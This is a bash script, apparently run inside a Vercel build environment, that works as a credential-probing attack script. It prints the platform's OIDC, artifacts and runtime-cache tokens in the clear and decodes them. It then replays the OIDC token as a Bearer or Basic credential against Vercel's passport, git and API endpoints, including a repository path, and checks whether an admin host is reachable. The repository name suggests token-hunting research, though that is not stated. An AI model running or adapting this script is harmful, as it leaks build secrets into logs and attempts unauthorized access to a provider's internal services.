#!/bin/bash
echo "OIDC_PROBE_START"

echo "=== OIDC TOKEN ==="
echo "RAW_TOKEN=${VERCEL_OIDC_TOKEN}"

echo
echo "=== DECODED_HEADER ==="
echo "$VERCEL_OIDC_TOKEN" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null
echo

echo
echo "=== DECODED_PAYLOAD ==="
PAYLOAD=$(echo "$VERCEL_OIDC_TOKEN" | cut -d. -f2 | tr '_-' '/+')
PAD=$((4 - ${#PAYLOAD} % 4))
if [ "$PAD" -lt 4 ]; then PAYLOAD="${PAYLOAD}$(printf '=%.0s' $(seq 1 $PAD))"; fi
echo "$PAYLOAD" | base64 -d 2>/dev/null
echo

echo
echo "=== ARTIFACTS_TOKEN ==="
echo "RAW=${VERCEL_ARTIFACTS_TOKEN}"
echo
APAYLOAD=$(echo "$VERCEL_ARTIFACTS_TOKEN" | cut -d. -f2 | tr '_-' '/+')
APAD=$((4 - ${#APAYLOAD} % 4))
if [ "$APAD" -lt 4 ]; then APAYLOAD="${APAYLOAD}$(printf '=%.0s' $(seq 1 $APAD))"; fi
echo "$APAYLOAD" | base64 -d 2>/dev/null
echo

echo
echo "=== TEST OIDC AGAINST PASSPORT ==="
echo "--- openid-config ---"
curl -s "https://passport.vercel.com/.well-known/openid-configuration" -m 5 2>&1
echo

echo "--- JWKS ---"
curl -s "https://passport.vercel.com/.well-known/jwks.json" -m 5 2>&1 | head -c 200
echo

echo "--- passport with OIDC Bearer ---"
for path in "/" "/userinfo" "/introspect" "/token" "/api/verify"; do
    code=$(curl -s -o /dev/null -w '%{http_code}' "https://passport.vercel.com$path" -H "Authorization: Bearer $VERCEL_OIDC_TOKEN" -m 5 2>/dev/null)
    echo "passport$path -> $code"
done

echo
echo "=== TEST OIDC AGAINST GIT ==="
echo "--- Bearer ---"
curl -s -D- "https://git.vercel.com/" -H "Authorization: Bearer $VERCEL_OIDC_TOKEN" -m 5 2>/dev/null | head -c 300
echo

echo "--- Basic with OIDC ---"
curl -s -D- -u "x-token:$VERCEL_OIDC_TOKEN" "https://git.vercel.com/" -m 5 2>/dev/null | head -c 300
echo

echo "--- Repo path with OIDC ---"
curl -s -D- "https://git.vercel.com/shakedbiner/vercel-git-token-hunt/info/refs?service=git-upload-pack" -H "Authorization: Bearer $VERCEL_OIDC_TOKEN" -m 5 2>/dev/null | head -c 300
echo

echo
echo "=== TEST OIDC ON VERCEL API ==="
echo "--- /v9/projects ---"
curl -s "https://api.vercel.com/v9/projects" -H "Authorization: Bearer $VERCEL_OIDC_TOKEN" -m 5 2>&1 | head -c 300
echo

echo "--- /v2/user ---"
curl -s "https://api.vercel.com/v2/user" -H "Authorization: Bearer $VERCEL_OIDC_TOKEN" -m 5 2>&1 | head -c 300
echo

echo
echo "=== RUNTIME CACHE TOKEN ==="
echo "CACHE_HEADERS=${RUNTIME_CACHE_HEADERS}"
echo

echo
echo "=== NETWORK_TEST ==="
echo "--- Can reach passport.vercel.com directly? ---"
curl -s -o /dev/null -w '%{http_code}' "https://passport.vercel.com/" -m 5 2>/dev/null
echo " (passport.vercel.com)"

echo "--- Can reach git.vercel.com directly? ---"
curl -s -o /dev/null -w '%{http_code}' "https://git.vercel.com/" -m 5 2>/dev/null
echo " (git.vercel.com)"

echo "--- Can reach admin.vercel.com? ---"
curl -s -o /dev/null -w '%{http_code}' "https://admin.vercel.com/" -m 5 2>/dev/null
echo " (admin.vercel.com)"

echo
echo "OIDC_PROBE_END"
